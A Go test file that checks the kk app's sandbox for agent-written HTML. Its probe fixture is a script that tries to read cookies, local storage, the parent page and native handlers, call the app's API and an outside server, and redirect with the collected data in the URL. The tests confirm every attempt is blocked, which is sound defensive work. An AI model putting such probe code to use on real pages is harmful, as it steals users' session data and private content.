package main

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
)

// htmlProbe is an agent's HTML that tries what an attacker's would, and hands what it found to kk as its answer. Its
// image comes from its script: the user's message, which the fake agent echoes, would draw a plain one.
func htmlProbe(kk, site string) string {
	return fmt.Sprintf(`Here is the probe.

<kk:html id="probe" title="Sandbox probe">
<p id="p" style="color: var(--text-strong)">Probing</p>
<script>
document.body.insertAdjacentHTML("beforeend", '<img src="%[2]s/image">');
const r = {};
const t = async (k, f) => { try { r[k] = String(await f()); } catch (e) { r[k] = e.name; } };
(async () => {
  await t("cookie", () => document.cookie);
  await t("storage", () => localStorage.length);
  await t("parent", () => parent.document.title);
  await t("app", () => typeof parent.webkit.messageHandlers);
  await t("kk", () => fetch("http://%[1]s/api/conversations").then((x) => x.status));
  await t("site", () => fetch("%[2]s/fetch", { mode: "no-cors" }).then((x) => x.type));
  document.getElementById("p").textContent = "Probed";
  kk.answer(r);
  setTimeout(() => { location.href = "%[2]s/away?" + encodeURIComponent(JSON.stringify(r)); }, 200);
})();
</script>
</kk:html>
`, kk, site)
}

func TestHtmlIsSourceInAWebBrowser(t *testing.T) {
	e := newEnv(t)
	id := e.mustKK("new", "claude", "-C", e.work, htmlProbe(e.addr, "http://127.0.0.1:1"))
	e.waitFor("answer", id, turnEnded)
	p := e.openPage(1400, 900)
	p.openSession(id)
	p.until(`document.querySelector(".msg.assistant .kk-html-source")`)
	var got struct {
		Frames int
		Head   string
		Source string
	}
	p.eval(`({ frames: document.querySelectorAll(".feed iframe").length, head: document.querySelector(".msg.assistant .kk-html-title").textContent,
		source: document.querySelector(".msg.assistant .kk-html-source").textContent })`, &got)
	if got.Frames != 0 || !strings.Contains(got.Head, "drawn only in the kk app") || !strings.HasPrefix(got.Source, `<p id="p"`) {
		t.Errorf("kk:html in a web browser: %+v", got)
	}
	p.shot("html-in-browser")
}

func TestHtmlSandboxInTheApp(t *testing.T) {
	e, _ := browserEnv(t)
	var mu sync.Mutex
	var reached []string
	site := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// The port may have been another test's kk, whose pages still ask it for their API.
		if strings.HasPrefix(r.URL.Path, "/api/") {
			return
		}
		mu.Lock()
		reached = append(reached, r.URL.Path)
		mu.Unlock()
	}))
	t.Cleanup(site.Close)
	id := e.mustKK("new", "claude", "-C", e.work, htmlProbe(e.addr, site.URL))
	e.waitFor("answer", id, turnEnded)
	e.mcp(id).tool("browser_navigate", map[string]any{"url": "about:blank"})
	p := e.appPage()
	p.openSession(id)
	staged := `document.querySelector(".msg.assistant .kk-html .kk-html-staged")`
	p.until(staged)
	var answer string
	p.eval(staged+`.textContent`, &answer)
	want := "cookie: SecurityError, storage: SecurityError, parent: SecurityError, app: SecurityError, kk: TypeError, site: TypeError"
	if answer != want {
		t.Errorf("the page found %q, want %q", answer, want)
	}
	time.Sleep(time.Second)
	var height float64
	p.eval(`document.querySelector(".msg.assistant .kk-html iframe").getBoundingClientRect().height`, &height)
	if height < 40 || height > 200 {
		t.Errorf("the frame is %vpx tall for one line", height)
	}
	mu.Lock()
	if len(reached) > 0 {
		t.Errorf("the page reached the network: %v", reached)
	}
	mu.Unlock()
	if c := e.conv(id); strings.Contains(fmt.Sprint(c.Events), "kk:answer form") {
		t.Errorf("an answer went to the agent before the user sent it")
	}
	p.shot("html-in-app")

	p.click(`document.querySelector(".msg.assistant .kk-html button.primary:not(:disabled)")`)
	text := "<kk:answer form=\"probe\">\n<kk:value name=\"cookie\">SecurityError</kk:value>\n<kk:value name=\"storage\">SecurityError</kk:value>\n<kk:value name=\"parent\">SecurityError</kk:value>\n<kk:value name=\"app\">SecurityError</kk:value>\n<kk:value name=\"kk\">TypeError</kk:value>\n<kk:value name=\"site\">TypeError</kk:value>\n</kk:answer>"
	e.waitFor("the answer", id, func(c convView) bool { return hasEvent(c, kindUser, text) })
	p.until(`document.querySelector(".msg.assistant .kk-html .kk-html-answer .muted")?.textContent.startsWith("Answered")`)
}
